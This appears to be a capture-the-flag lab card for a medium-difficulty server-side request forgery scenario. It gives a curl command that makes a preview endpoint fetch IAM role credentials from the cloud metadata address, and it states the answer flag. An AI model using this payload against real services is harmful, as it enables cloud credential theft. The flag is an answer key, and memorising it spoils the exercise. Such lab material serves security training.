# Scenario 075 — SSRF to AWS-style metadata service (169.254.169.254)

**Port:** 8075 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SSRF-METADATA

`curl 'http://localhost:8075/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/role'`

## Flag
`FLAG{675b462893f5175a5cd410e02640eb38}`
